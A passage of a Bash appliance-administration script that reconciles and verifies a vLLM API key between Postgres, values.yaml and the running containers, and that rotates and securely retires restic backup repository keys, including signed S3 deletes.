  printf "provider = 'VLLM' AND (name = 'vLLM Local' OR config->>'baseUrl' IS NULL OR config->>'baseUrl' LIKE '%s%%')" "$prefix"
}

# Postgres deployment by name pattern, never hardcoded: the chart derives every
# resource name from `appName` (backup.sh:295-297). The `|| true` is not
# decoration — the pipeline's grep exits 1 when nothing matches, and under
# `set -o pipefail` that kills the CALLER before it can report why.
vllm_pg_deploy() {
  if [[ -n "${PG_DEPLOY:-}" ]]; then
    printf '%s' "$PG_DEPLOY"
    return 0
  fi
  kc -n "$NAMESPACE" get deploy -o name 2>/dev/null \
    | sed -n 's|^deployment.apps/||p' | grep -- '-postgres$' | head -1 || true
}

# The key reaches curl through a header FILE (`-H @file`, curl >= 7.55), never
# on its argv: /proc/*/cmdline is readable by every local process, and a chat
# completion probe keeps that argv alive for up to 60 seconds. mktemp's 0600
# is the whole protection; the file is removed as soon as curl returns.
vllm_auth_header_file() { # vllm_auth_header_file KEY -> PATH
  local f=""
  f="$(mktemp)" || return 1
  printf 'Authorization: Bearer %s\n' "$1" > "$f"
  printf '%s' "$f"
}

# The one curl here that is NOT `-fsS`, and it has to be: `-f` turns a 401 into
# exit 22 and throws the status code away, and the status code IS the answer.
# `|| true` sits INSIDE the substitution so curl's own "000" survives a connect
# failure (it prints 000 and exits 7).
vllm_http_code() { # vllm_http_code URL KEY TIMEOUT [JSON_BODY]
  local url="$1" key="$2" tmo="$3" body="${4:-}" code="" hdr=""
  hdr="$(vllm_auth_header_file "$key")" || { printf '000'; return 0; }
  if [[ -n "$body" ]]; then
    code="$(curl -s -o /dev/null -m "$tmo" -w '%{http_code}' \
              -H "@$hdr" -H 'Content-Type: application/json' \
              --data-binary "$body" "$url" 2>/dev/null || true)"
  else
    code="$(curl -s -o /dev/null -m "$tmo" -w '%{http_code}' \
              -H "@$hdr" "$url" 2>/dev/null || true)"
  fi
  rm -f "$hdr"
  printf '%s' "${code:-000}"
}

# vLLM's api-key check is ASGI middleware: it runs BEFORE routing and before
# body validation. So 400/404/422/500 all mean the Authorization header was
# ACCEPTED and something else was wrong — which is what makes a cheap probe
# definitive. Only 401/403 is a bad key; only a transport failure or an nginx
# upstream error means vLLM was never reached.
vllm_verdict() { # vllm_verdict HTTP_CODE -> ok|denied|down
  case "$1" in
    401|403)            printf 'denied' ;;
    000|502|503|504|"") printf 'down' ;;
    *)                  printf 'ok' ;;
  esac
}

# Realign the stored row. Idempotent, and never fatal to its caller: a database
# that is not up yet, or an app whose migrations have not run, is a normal state
# during a first install.
reconcile_vllm_db_key() { # reconcile_vllm_db_key KEY BASE_URL
  local key="$1" url="$2" pg="" out="" scope=""
  if ! vllm_key_sane "$key"; then
    warn "vLLM provider key: '$key' is not a key shape this installer produces —"
    warn "  the AIProvider row was left alone and NO SQL was built."
    return 0
  fi
  if ! vllm_url_sane "$url"; then
    warn "vLLM provider key: '$url' is not a usable base URL (host:port required) —"
    warn "  the AIProvider row was left alone and NO SQL was built."
    return 0
  fi
  pg="$(vllm_pg_deploy)"
  if [[ -z "$pg" ]]; then
    warn "vLLM provider key: no *-postgres deployment in ns/$NAMESPACE — nothing to realign."
    return 0
  fi
  scope="$(vllm_row_scope "$url")"

  # One round trip, SQL on stdin. Three deliberate choices:
  #  • the `sh -c` argument is SINGLE-quoted so $POSTGRES_* expand INSIDE the
  #    pod (backup.sh:869's rule): no password on a host argv, and the API key
  #    never reaches an argv at all — it arrives on stdin.
  #  • the heredoc is UNQUOTED so the values interpolate, which is why the SQL
  #    contains no `$`, no backtick and no backslash-escape anywhere, and why
  #    the table guard is psql's `\if` rather than a `DO $$ ... $$` block.
  #  • the guard CANNOT live inside the statement: naming a missing table fails
  #    at PARSE time. `\if` discards the branch client-side, so nothing is sent.
  # The data-modifying CTE makes stdout a deterministic `realigned=N` from a
  # SELECT rather than psql's `UPDATE n` command tag, which `-q` suppresses.
  out="$(kc -n "$NAMESPACE" exec -i "deploy/$pg" -- \
           sh -c 'PGPASSWORD="$POSTGRES_PASSWORD" psql -tAq -v ON_ERROR_STOP=1 -U "$POSTGRES_USER" -d "$POSTGRES_DB" -f -' 2>/dev/null <<SQL
SELECT CASE WHEN to_regclass('"public"."AIProvider"') IS NULL THEN 'off' ELSE 'on' END AS have_ai \gset
\if :have_ai
WITH realigned AS (
  UPDATE "public"."AIProvider"
     SET config = jsonb_set(
                    jsonb_set(coalesce(config, '{}'::jsonb),
                              '{apiKey}', to_jsonb('$key'::text), true),
                    '{baseUrl}', to_jsonb('$url'::text), true),
         "updatedAt" = now()
   WHERE $scope
     AND (config->>'apiKey' IS DISTINCT FROM '$key'
       OR config->>'baseUrl' IS DISTINCT FROM '$url')
  RETURNING 1
)
SELECT 'realigned=' || count(*) FROM realigned;
\else
\echo realigned=no-table
\endif
SQL
  )" || out=""
  case "$out" in
    realigned=no-table)
      info "vLLM provider key: no AIProvider table yet (the app's migrations have not run) — nothing to realign." ;;
    realigned=0)
      info "vLLM provider key: the stored row already matches this box." ;;
    realigned=[1-9]*)
      log "vLLM provider key: realigned ${out#realigned=} AIProvider row(s) onto the current key."
      info "  That row is the only copy an LLM call reads; a key change anywhere"
      info "  else leaves it stale and every call 401s with every pod Running." ;;
    "")
      warn "vLLM provider key: could not reach the database in deploy/$pg — row NOT realigned." ;;
    *)
      warn "vLLM provider key: unexpected psql output while realigning: $out" ;;
  esac
  :
}

# Read the key back OUT of Postgres and ask vLLM about it. Never dies: it
# records its verdict in VLLM_DB_VERIFIED and lets the caller decide. DEEP=1
# also exercises chat + embeddings (the two routes the nginx proxy sends to
# DIFFERENT containers), DEEP=0 stops at /v1/models.
verify_vllm_db_key() { # verify_vllm_db_key BASE_URL [DEEP]
  VLLM_DB_VERIFIED=unknown
  local url="$1" deep="${2:-0}" pg="" raw="" base="" dbkey="" scope=""
  local code="" verdict="" tries=2 i=0 bad=0
  local -a klist=()
  if ! vllm_url_sane "$url"; then
    warn "stored vLLM key NOT verified: '$url' is not a usable base URL."
    return 0
  fi
  pg="$(vllm_pg_deploy)"
  if [[ -z "$pg" ]]; then
    warn "stored vLLM key NOT verified: no *-postgres deployment in ns/$NAMESPACE."
    return 0
  fi
  base="${url%/v1}"
  scope="$(vllm_row_scope "$url")"

  # The SAME row scope the reconcile used, so the two can never disagree about
  # which row is ours. The `rows` sentinel is what separates "the table is there
  # and empty" from "psql never ran" — both are otherwise an empty string.
  raw="$(kc -n "$NAMESPACE" exec -i "deploy/$pg" -- \
           sh -c 'PGPASSWORD="$POSTGRES_PASSWORD" psql -tAq -v ON_ERROR_STOP=1 -U "$POSTGRES_USER" -d "$POSTGRES_DB" -f -' 2>/dev/null <<SQL
SELECT CASE WHEN to_regclass('"public"."AIProvider"') IS NULL THEN 'off' ELSE 'on' END AS have_ai \gset
\if :have_ai
\echo rows
SELECT DISTINCT 'k=' || coalesce(config->>'apiKey', '')
  FROM "public"."AIProvider"
 WHERE $scope;
\else
\echo no-table
\endif
SQL
  )" || raw=""

  if [[ -z "$raw" ]]; then
    warn "could not read the stored provider key out of deploy/$pg — NOT verified."
    return 0
  fi
  if [[ "$raw" == "no-table" ]]; then
    warn "no AIProvider table yet (the app's migrations have not run) — nothing to verify."
    VLLM_DB_VERIFIED=notable
    return 0
  fi
  # Every row comes back as `k=<key>`, so a row whose config carries NO apiKey
  # is an EMPTY key rather than an absent line — otherwise it would be
  # indistinguishable from "no row at all" and a stale box would pass as fresh.
  mapfile -t klist < <(awk '/^k=/ {print substr($0, 3)}' <<<"$raw")
  if (( ${#klist[@]} == 0 )); then
    warn "no vLLM provider row on this box yet — nothing to verify."
    warn "  The app seeds one per organization, at its creation. Until the"
    warn "  first exists there is nothing that can be stale."
    VLLM_DB_VERIFIED=norow
    return 0
  fi
  if (( ${#klist[@]} > 1 )); then
    warn "${#klist[@]} DIFFERENT stored keys across the vLLM rows — realignment did not converge."
    VLLM_DB_VERIFIED=stale
    return 0
  fi
  dbkey="${klist[0]}"
  if [[ -z "$dbkey" ]]; then
    warn "the stored vLLM provider row carries NO apiKey field at all."
    warn "  The app omits it when its own env var is empty (vllm-provider.ts:42-44)."
    VLLM_DB_VERIFIED=stale
    return 0
  fi

  if [[ "$deep" == "1" ]]; then
    tries=6
  fi
  verdict=down
  for (( i = 0; i < tries; i++ )); do
    code="$(vllm_http_code "$base/v1/models" "$dbkey" 5)"
    verdict="$(vllm_verdict "$code")"
    if [[ "$verdict" != "down" ]]; then
      break
    fi
    sleep 10
  done
  if [[ "$verdict" == "denied" ]]; then
    warn "the key STORED IN POSTGRES is REJECTED by vLLM (HTTP $code on /v1/models)."
    VLLM_DB_VERIFIED=stale
    return 0
  fi
  if [[ "$verdict" == "down" ]]; then
    warn "vLLM did not answer /v1/models (HTTP $code) — stored key NOT verified."
    warn "  This is NOT a failure: the models can still be loading."
    warn "  Watch: docker logs -f suite366-vllm-llm"
    return 0
  fi
  info "  stored key accepted on /v1/models (HTTP $code)."
  VLLM_DB_VERIFIED=ok
  if [[ "$deep" != "1" ]]; then
    return 0
  fi

  # /v1/embeddings is the ONLY call that proves the embed container holds the
  # same key: lib/vllm.sh:66-73 recreates the stack only when llm/.env changed,
  # so a partial restart really can leave one container on the old key.
  if [[ -n "${LLM_MODEL:-}" ]]; then
    case "$(vllm_verdict "$(vllm_http_code "$base/v1/chat/completions" "$dbkey" 60 \
              "{\"model\":\"$LLM_MODEL\",\"messages\":[{\"role\":\"user\",\"content\":\"ping\"}],\"max_tokens\":1}")")" in
      denied) bad=1; warn "  /v1/chat/completions REJECTED the stored key." ;;
      down)   warn "  /v1/chat/completions did not answer — not verified (models loading?)." ;;
      *)      info "  stored key accepted on /v1/chat/completions." ;;
    esac
  fi
  # A profile that runs the generative model alone (orcasaq-batch) has no
  # embed container: nothing to verify there, and "did not answer" would be
  # a false alarm on every run.
  if [[ -n "${EMBED_MODEL:-}" ]] && command -v docker >/dev/null 2>&1 \
     && ! docker inspect suite366-vllm-embed >/dev/null 2>&1; then
    info "  /v1/embeddings: no embed container (the active profile serves none) — skipped."
  elif [[ -n "${EMBED_MODEL:-}" ]]; then
    case "$(vllm_verdict "$(vllm_http_code "$base/v1/embeddings" "$dbkey" 30 \
              "{\"model\":\"$EMBED_MODEL\",\"input\":\"ping\"}")")" in
      denied) bad=1; warn "  /v1/embeddings REJECTED the stored key (the embed container is on another key)." ;;
      down)   warn "  /v1/embeddings did not answer — not verified (models loading?)." ;;
      *)      info "  stored key accepted on /v1/embeddings." ;;
    esac
  fi
  if (( bad )); then
    VLLM_DB_VERIFIED=stale
  fi
  :
}

# Derive the key, the unified-proxy URL and the model names from the box itself,
# for the two standalone scripts that know none of them. llm/.env comes FIRST on
# purpose: it is the file the vLLM containers read at start, so it holds the key
# that will actually be ACCEPTED. values.yaml is only what the app was TOLD.
# Read line by line rather than sourced — llm/.env also carries HF_TOKEN, and
# these scripts have no business holding it even briefly.
# Returns NON-ZERO when no key can be found, so callers must use `if`.
vllm_local_env() {
  VLLM_KEY=""; VLLM_URL=""
  local envf="$DATA_DIR/llm/.env" vals="$DATA_DIR/values.yaml" ip="" port="" vkey=""
  if [[ -f "$envf" ]]; then
    VLLM_KEY="$(sed -n 's/^VLLM_API_KEY=//p' "$envf" | head -1)"
    ip="$(sed -n 's/^BIND_IP=//p' "$envf" | head -1)"
    port="$(sed -n 's/^PROXY_PORT=//p' "$envf" | head -1)"
    LLM_MODEL="${LLM_MODEL:-$(sed -n 's/^LLM_MODEL=//p' "$envf" | head -1)}"
    EMBED_MODEL="${EMBED_MODEL:-$(sed -n 's/^EMBED_MODEL=//p' "$envf" | head -1)}"
    if [[ -n "$ip" && -n "$port" ]]; then
      VLLM_URL="http://$ip:$port/v1"
    fi
  fi
  # A SKIP_VLLM box has no llm/.env at all; values.yaml always exists — it is
  # what lib/preflight.sh:466-467 itself reads back on a re-run.
  if [[ -z "$VLLM_KEY" && -f "$vals" ]]; then
    VLLM_KEY="$(sed -n 's/.*VLLM_API_KEY: *"\(sk-[^"]*\)".*/\1/p' "$vals" | head -1)"
  fi
  if [[ -z "$VLLM_URL" && -f "$vals" ]]; then
    VLLM_URL="$(sed -n 's|.*VLLM_BASE_URL: *"\(http://[^"]*\)".*|\1|p' "$vals" | head -1)"
  fi
  # The divergence nobody checks today: if these two disagree, the app's own env
  # and the running containers hold DIFFERENT keys, and realigning the database
  # to either one still leaves the other path 401ing. Only a re-render plus a
  # helm upgrade fixes that, so say it instead of silently picking a winner.
  if [[ -f "$envf" && -f "$vals" ]]; then
    vkey="$(sed -n 's/.*VLLM_API_KEY: *"\(sk-[^"]*\)".*/\1/p' "$vals" | head -1)"
    if [[ -n "$vkey" && -n "$VLLM_KEY" && "$vkey" != "$VLLM_KEY" ]]; then
      warn "values.yaml and llm/.env carry DIFFERENT vLLM keys — the app's own env is"
      warn "  wrong whatever the database says. Re-run: sudo $DATA_DIR/install.sh"
    fi
  fi
  [[ -n "$VLLM_KEY" && -n "$VLLM_URL" ]]
}

# --- suite-366 >= 1.19.0: the app keeps NO vLLM row ---------------------------
# From that release the box's vLLM is an INCLUDED provider, `system-local`: the
# app reads VLLM_BASE_URL / VLLM_API_KEY from its own env (values.yaml -> the
# chart's Secret) and the active model from /appliance-llm/state.json, at run
# time, and migrates the old "vLLM Local" rows away at boot. Copy (5) above is
# gone, so realigning or verifying it would test a row that no longer exists.
# Everything DB-side below is skipped on such an app; it goes entirely at the
# release after every box runs >= 1.19.0.
#
# The version is the image tag of the RUNNING drive-app deployment (update.sh
# read_current_state's rule: the values.yaml pin can be ahead of reality when a
# helm upgrade failed), the pin only when the cluster is unreadable.
suite_app_version() {
  local v=""
  v="$(kc -n "$NAMESPACE" get deploy \
         -o jsonpath='{range .items[*].spec.template.spec.containers[*]}{.image}{"\n"}{end}' 2>/dev/null \
       | sed -n 's|.*/suite-366:||p' | head -1 || true)"
  if [[ -z "$v" && -f "$DATA_DIR/values.yaml" ]]; then
    v="$(sed -n 's/^  tag: "\(.*\)"/\1/p' "$DATA_DIR/values.yaml" | head -1)"
  fi
  printf '%s' "$v"
}

# True when the installed app reads the vLLM key from its env (>= 1.19.0).
# An unknown or unparsable version (a prerelease suffix included) is FALSE: the
# old path is harmless on a new app, the new path is a silent 401 on an old one.
app_has_local_provider() {
  local v="" min="1.19.0"
  v="$(suite_app_version)"
  v="${v#v}"
  if [[ ! "$v" =~ ^[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
    return 1
  fi
  [[ "$(printf '%s\n%s\n' "$min" "$v" | sort -V | head -1)" == "$min" ]]
}

# The new path's check: ask vLLM with the key the APP holds — values.yaml, which
# the chart turns into the app's env — and nothing read out of Postgres. Same
# probes and the same verdicts as verify_vllm_db_key, recorded in
# VLLM_APP_KEY_VERIFIED; VLLM_DB_VERIFIED=local says "no row, by design", which
# every DB-side consumer (summary, gate, apply.json) reads as "not ours".
verify_vllm_app_key() { # verify_vllm_app_key BASE_URL KEY [DEEP]
  VLLM_DB_VERIFIED=local
  VLLM_APP_KEY_VERIFIED=unknown
  local url="$1" key="$2" deep="${3:-0}" base="" code="" verdict="" tries=2 i=0 bad=0
  if ! vllm_url_sane "$url"; then
    warn "app's vLLM key NOT verified: '$url' is not a usable base URL."
    return 0
  fi
  if [[ -z "$key" ]]; then
    warn "app's vLLM key NOT verified: no VLLM_API_KEY in values.yaml nor llm/.env."
    return 0
  fi
  base="${url%/v1}"
  if [[ "$deep" == "1" ]]; then
    tries=6
  fi
  verdict=down
  for (( i = 0; i < tries; i++ )); do
    code="$(vllm_http_code "$base/v1/models" "$key" 5)"
    verdict="$(vllm_verdict "$code")"
    if [[ "$verdict" != "down" ]]; then
      break
    fi
    sleep 10
  done
  if [[ "$verdict" == "denied" ]]; then
    warn "the key the app holds (values.yaml -> its env) is REJECTED by vLLM (HTTP $code on /v1/models)."
    VLLM_APP_KEY_VERIFIED=stale
    return 0
  fi
  if [[ "$verdict" == "down" ]]; then
    warn "vLLM did not answer /v1/models (HTTP $code) — the app's key NOT verified."
    warn "  This is NOT a failure: the models can still be loading."
    warn "  Watch: docker logs -f suite366-vllm-llm"
    return 0
  fi
  info "  the app's key accepted on /v1/models (HTTP $code)."
  VLLM_APP_KEY_VERIFIED=ok
  if [[ "$deep" != "1" ]]; then
    return 0
  fi
  if [[ -n "${LLM_MODEL:-}" ]]; then
    case "$(vllm_verdict "$(vllm_http_code "$base/v1/chat/completions" "$key" 60 \
              "{\"model\":\"$LLM_MODEL\",\"messages\":[{\"role\":\"user\",\"content\":\"ping\"}],\"max_tokens\":1}")")" in
      denied) bad=1; warn "  /v1/chat/completions REJECTED the app's key." ;;
      down)   warn "  /v1/chat/completions did not answer — not verified (models loading?)." ;;
      *)      info "  the app's key accepted on /v1/chat/completions." ;;
    esac
  fi
  if [[ -n "${EMBED_MODEL:-}" ]] && command -v docker >/dev/null 2>&1 \
     && ! docker inspect suite366-vllm-embed >/dev/null 2>&1; then
    info "  /v1/embeddings: no embed container (the active profile serves none) — skipped."
  elif [[ -n "${EMBED_MODEL:-}" ]]; then
    case "$(vllm_verdict "$(vllm_http_code "$base/v1/embeddings" "$key" 30 \
              "{\"model\":\"$EMBED_MODEL\",\"input\":\"ping\"}")")" in
      denied) bad=1; warn "  /v1/embeddings REJECTED the app's key (the embed container is on another key)." ;;
      down)   warn "  /v1/embeddings did not answer — not verified (models loading?)." ;;
      *)      info "  the app's key accepted on /v1/embeddings." ;;
    esac
  fi
  if (( bad )); then
    VLLM_APP_KEY_VERIFIED=stale
  fi
  :
}

# reconcile_and_check_vllm_db's branch for an app >= 1.19.0: nothing to realign,
# only the env key to prove. values.yaml FIRST here — the reverse of
# vllm_local_env's order — because the question is no longer "what will the
# containers accept" but "does the key the app was given work".
check_vllm_app_key() { # check_vllm_app_key DEEP(0|1)
  local deep="${1:-0}" appkey=""
  VLLM_DB_VERIFIED=local
  VLLM_APP_KEY_VERIFIED=unknown
  info "vLLM key: the app (>= 1.19.0, included provider system-local) reads it from its env — no database row to realign."
  if ! vllm_local_env; then
    warn "vLLM key: no key in $DATA_DIR/llm/.env nor values.yaml — NOT verified."
    return 0
  fi
  if [[ -f "$DATA_DIR/values.yaml" ]]; then
    appkey="$(sed -n 's/.*VLLM_API_KEY: *"\(sk-[^"]*\)".*/\1/p' "$DATA_DIR/values.yaml" | head -1)"
  fi
  verify_vllm_app_key "$VLLM_URL" "${appkey:-$VLLM_KEY}" "$deep"
  if [[ "${VLLM_APP_KEY_VERIFIED:-unknown}" == "stale" ]]; then
    warn "The vLLM key the app holds (values.yaml -> its env) is REJECTED by vLLM —"
    warn "  every LLM call in the app will 401. Re-run: sudo $DATA_DIR/install.sh"
  fi
  :
}

# One line per call site in the standalone scripts. DEEP=1 after something that
# re-pushed the Secret or reloaded the database; DEEP=0 for the daily check,
# which must not POST to the LLM every night.
reconcile_and_check_vllm_db() { # reconcile_and_check_vllm_db DEEP(0|1)
  local deep="${1:-0}"
  if app_has_local_provider; then
    check_vllm_app_key "$deep"
    return 0
  fi
  if ! vllm_local_env; then
    warn "vLLM provider key: no key in $DATA_DIR/llm/.env nor values.yaml — DB row left alone."
    return 0
  fi
  reconcile_vllm_db_key "$VLLM_KEY" "$VLLM_URL"
  verify_vllm_db_key "$VLLM_URL" "$deep"
  if [[ "${VLLM_DB_VERIFIED:-unknown}" == "stale" ]]; then
    warn "The vLLM key stored in Postgres is REJECTED by vLLM — every LLM call in"
    warn "  the app will 401. Re-run: sudo $DATA_DIR/install.sh"
  fi
  :
}

# <<< END SHARED vllm-db BLOCK <<<

do_status() {
  if [[ ! -e "$STATE_JSON" && ! -L "$STATE_JSON" ]]; then
    warn "no backup state yet ($STATE_JSON absent)."
    return 1
  fi
  if ! own_regular_file "$STATE_JSON"; then
    warn "$STATE_JSON is not a file this agent wrote — not reading it (the next run replaces it)."
    return 1
  fi
  cat "$STATE_JSON"
  configured || return 1
  local st
  st="$(sed -n 's/.*"status": *"\([^"]*\)".*/\1/p' "$STATE_JSON" | head -1)"
  [[ "$st" == "success" ]]
}

# --- key rotation -------------------------------------------------------------------
# The sequence, and why it has to be a new repository: KEY ROTATION in the header.

# restic against an explicit repository and key, whatever the configured ones
# are. restic_env must have run first (HOME, cache, S3 credentials).
res_at() { # res_at REPO PASS_FILE ARGS...
  local repo="$1" pass="$2"
  shift 2
  RESTIC_REPOSITORY="$repo" RESTIC_PASSWORD_FILE="$pass" "$RESTIC_BIN" "$@"
}
# Same, with a source repository for `init --copy-chunker-params` and `copy`.
res_from() { # res_from FROM_REPO FROM_PASS_FILE REPO PASS_FILE ARGS...
  local from="$1" from_pass="$2" repo="$3" pass="$4"
  shift 4
  RESTIC_FROM_REPOSITORY="$from" RESTIC_FROM_PASSWORD_FILE="$from_pass" \
  RESTIC_REPOSITORY="$repo" RESTIC_PASSWORD_FILE="$pass" "$RESTIC_BIN" "$@"
}

# The ids of every snapshot in `restic snapshots --json` (stdin), on one line.
# Non-zero when stdin is not that JSON: a listing that failed must never read
# as "no snapshots".
snapshot_ids() {
  python3 -c '
import json, sys
try:
    snaps = json.load(sys.stdin)
except Exception:
    sys.exit(1)
if not isinstance(snaps, list):
    sys.exit(1)
print(" ".join(s["id"] for s in snaps if isinstance(s, dict) and s.get("id")))
'
}

# Where a rotation builds: the configured repository minus the /key-<stamp> an
# earlier rotation added, so that rotations sit side by side instead of nesting.
repo_base() { # repo_base REPO
  local r="${1%/}"
  printf '%s' "$r" | sed -E 's#/key-[0-9]{8}T[0-9]{6}Z$##'
}

# DELETE one object of an s3: repository, signed with the destination's own
# credentials — the same curl SigV4 idiom suite366-fleet uses, credentials on
# stdin, never on the command line. 0 when the object is gone.
s3_delete_object() { # s3_delete_object REPO OBJECT
  local r="${1#s3:}" region code
  [[ -n "${BACKUP_S3_ACCESS_KEY:-}" && -n "${BACKUP_S3_SECRET_KEY:-}" ]] || return 1
  have curl || return 1
  case "$r" in
    https://*|http://*) ;;
    *) r="https://$r" ;;
  esac
  region="${BACKUP_S3_REGION:-}"
  if [[ -z "$region" ]]; then
    region="$(sed -nE 's#^https?://s3\.([a-z0-9-]+)\.(scw\.cloud|amazonaws\.com)(/.*)?$#\1#p' <<<"$r")"
    region="${region:-us-east-1}"
  fi
  code="$(printf 'user = "%s:%s"\n' "$BACKUP_S3_ACCESS_KEY" "$BACKUP_S3_SECRET_KEY" \
    | curl -sS -o /dev/null -X DELETE -m 30 -w '%{http_code}' -K - \
        --aws-sigv4 "aws:amz:$region:s3" \
        -H 'x-amz-content-sha256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855' \
        "${r%/}/$2" 2>/dev/null || true)"
  [[ "$code" == "204" || "$code" == "200" ]]
}

# What a destroyed repository still holds: its config and the one throwaway
# key — both useless without the password nobody kept, but not "deleted".
# Removed where the backend allows it from here. NEVER the whole directory:
# the repository that replaces it may be a sub-directory of it (key-<stamp>).
remove_repo_residue() { # remove_repo_residue REPO KEY_ID
  local repo="$1" kid="$2" d
  case "$repo" in
    /*)
      rm -f -- "$repo/config" "$repo/keys/$kid"
      for d in data index keys snapshots locks; do
        if [[ -d "$repo/$d" ]]; then
          find "$repo/$d" -depth -type d -empty -delete 2>/dev/null || true
        fi
      done
      rmdir -- "$repo" 2>/dev/null || true
      ;;
    s3:*)
      if s3_delete_object "$repo" config && s3_delete_object "$repo" "keys/$kid"; then
        info "the old repository's last two objects are deleted."
      else
        warn "the old repository's config and keys/$kid could not be deleted — unreadable without the discarded key."
      fi
      ;;
    *)
      info "two unreadable objects remain at $(redact_repo "$repo"): config and keys/$kid (this backend is not cleaned from here)."
      ;;
  esac
}

# Make REPO unreadable for good, with the key that opens it: every snapshot
# forgotten and pruned (the data is gone), then every key replaced by a
# throwaway whose password is never written down (the master key is gone with
# it), then the leftovers removed (remove_repo_residue). 0 when nothing in REPO
# opens any more. restic exits 10 for "no repository there" (>= 0.17), which is
# nothing to destroy; any other failure is NOT taken for "already gone" — a
# network error read that way would discard the only key able to finish.
shred_repo() { # shred_repo REPO PASS_FILE
  local repo="$1" pass="$2" rc=0 ids throw listing tid others k
  res_at "$repo" "$pass" cat config >/dev/null 2>&1 || rc=$?
  if (( rc != 0 )); then
    if (( rc == 10 )) || [[ "$repo" == /* && ! -e "$repo/config" ]]; then
      info "no repository at $(redact_repo "$repo") — nothing to destroy."
      return 0
    fi
    warn "cannot open $(redact_repo "$repo") with its key (restic exit $rc)."
    return 1
  fi
  ids="$(res_at "$repo" "$pass" snapshots --json 2>/dev/null | snapshot_ids)" || return 1
  if [[ -n "$ids" ]]; then
    # shellcheck disable=SC2086 # one argument per snapshot id
    res_at "$repo" "$pass" forget $ids >/dev/null || return 1
  fi
  res_at "$repo" "$pass" prune --max-unused 0 >/dev/null || return 1
  throw="$(mktemp "$PRIVATE_DIR/.throwaway.XXXXXX")"
  openssl rand -base64 32 > "$throw"
  if ! res_at "$repo" "$pass" key add --new-password-file "$throw" >/dev/null 2>&1; then
    rm -f -- "$throw"
    return 1
  fi
  # The throwaway first, then every other key: the one this agent came in
  # with, and any an operator may have added by hand.
  listing="$(res_at "$repo" "$throw" key list --json 2>/dev/null | python3 -c '
import json, sys
keys = json.load(sys.stdin)
print(" ".join([k["id"] for k in keys if k.get("current")] + [k["id"] for k in keys if not k.get("current")]))
' 2>/dev/null)" || { rm -f -- "$throw"; return 1; }
  read -r tid others <<<"$listing"
  if [[ -z "$tid" ]]; then
    rm -f -- "$throw"
    return 1
  fi
  for k in $others; do
    if ! res_at "$repo" "$throw" key remove "$k" >/dev/null 2>&1; then
      rm -f -- "$throw"
      return 1
    fi
  done
  rm -f -- "$throw"
  remove_repo_residue "$repo" "$tid"
  return 0
}

rotation_set_failed() { # rotation_set_failed ERROR — ROT_STEP keeps where it failed
  ROT_STATUS="failed"; ROT_ERROR="$1"; ROT_FINISHED="$(now_utc)"
  save_rotation_state
}

# Refused before anything started. The state says why, for the UI.
rotation_refuse() { # rotation_refuse WHY
  ROT_STEP=""; ROT_STARTED="$(now_utc)"
  rotation_set_failed "refused: $1"
  write_state_json
  die "key rotation refused: $1"
}

# Before the switch nothing on the box has changed: undo what was built (the
# half-made repository, its key) and record why. Does not exit — settle_rotation
# runs it on behalf of a nightly backup that must go on afterwards.
rotation_abandon() { # rotation_abandon ERROR
  trap - EXIT
  warn "key rotation abandoned: $1"
  restic_env
  if [[ -s "$NEXT_PASS_FILE" && -n "$ROT_NEW_REPO" ]]; then
    shred_repo "$ROT_NEW_REPO" "$NEXT_PASS_FILE" >/dev/null 2>&1 \
      || warn "the half-built repository $(redact_repo "$ROT_NEW_REPO") could not be removed — unreadable: its key is discarded now."
  fi
  rm -f -- "$NEXT_PASS_FILE"
  ROT_NEW_REPO=""
  rotation_set_failed "$1"
  write_state_json
}

rot_fail() { # rot_fail ERROR — inside do_rotate_key
  rotation_abandon "$1"
  die "key rotation failed: $1 — nothing was changed: the current key and repository are still in use."
}

# Step 5, the switch. Every step can be replayed: a box that loses power in
# here finishes it at the next invocation (settle_rotation), and replaying a
# step that already happened changes nothing. repo.pass is the old key for as
# long as repo.pass.next exists.
rotation_commit() {
  local tmp
  ensure_backup_dir
  if [[ -s "$NEXT_PASS_FILE" ]]; then
    if [[ ! -s "$PREV_PASS_FILE" ]]; then
      tmp="$(mktemp "$PRIVATE_DIR/repo.pass.previous.XXXXXX")"
      cat -- "$PASS_FILE" > "$tmp"
      chmod 0600 "$tmp"
      mv -fT -- "$tmp" "$PREV_PASS_FILE"
    fi
    chmod 0600 "$NEXT_PASS_FILE"
    mv -fT -- "$NEXT_PASS_FILE" "$PASS_FILE"
  fi
  write_backup_env "$ROT_NEW_REPO" "$BACKUP_S3_ACCESS_KEY" "$BACKUP_S3_SECRET_KEY" \
    "$BACKUP_S3_REGION" "$BACKUP_KEEP_DAILY" "$BACKUP_KEEP_WEEKLY" "$BACKUP_KEEP_MONTHLY" \
    "$BACKUP_SCHEDULE" "${ROT_BY:-unknown} (key rotation)"
  load_backup_env
  publish_reveal "$(head -1 "$PASS_FILE")"
  KEY_ROTATED_AT="$(now_utc)"
  ROT_STATUS="awaiting_ack"; ROT_STEP=""; ROT_ERROR=""
  save_rotation_state
}

recover_rotation() {
  if [[ "$ROT_STEP" == "switching" ]]; then
    rotation_commit
    load_previous_state
    write_state_json
    warn "the interrupted key rotation was already switching — the switch is completed; the new key waits in the app."
  else
    rotation_abandon "interrupted at step ${ROT_STEP:-?} (the appliance restarted, or the agent was stopped) — nothing was changed; start the rotation again"
  fi
}

# An unplanned exit of do_rotate_key (set -e, a signal): settle it on the way
# out rather than leave `running` behind for the next invocation to find.
rotation_on_exit() {
  [[ "$ROT_STATUS" == "running" ]] || return 0
  recover_rotation
}

# `running` with nobody holding the lock is a rotation that died (power cut,
# OOM kill). Run before every mode that touches the repository or its key.
settle_rotation() {
  [[ "$ROT_STATUS" == "running" ]] || return 0
  exec 8>"$LOCK_FILE"
  if ! flock -n 8; then
    exec 8>&-
    return 0
  fi
  warn "a key rotation was interrupted (step: ${ROT_STEP:-?}) — settling it."
  recover_rotation
  flock -u 8
  exec 8>&-
}

# Step 6. Destroys nothing unless the repository in use opens with the key in
# use and the old key does NOT open it: a mix-up here would destroy the live
# backups instead of the retired ones.
delete_old_repository() {
  local why=""
  restic_env
  if [[ -z "$ROT_OLD_REPO" || ! -s "$PREV_PASS_FILE" ]]; then
    why="the previous key or the old repository's location is missing on this box"
  elif [[ "$ROT_OLD_REPO" == "$BACKUP_REPO" ]]; then
    why="the old repository is the one in use"
  elif ! res cat config >/dev/null 2>&1; then
    why="the repository in use does not open with the key in use"
  elif res_at "$BACKUP_REPO" "$PREV_PASS_FILE" cat config >/dev/null 2>&1; then
    why="the previous key opens the repository in use"
  fi
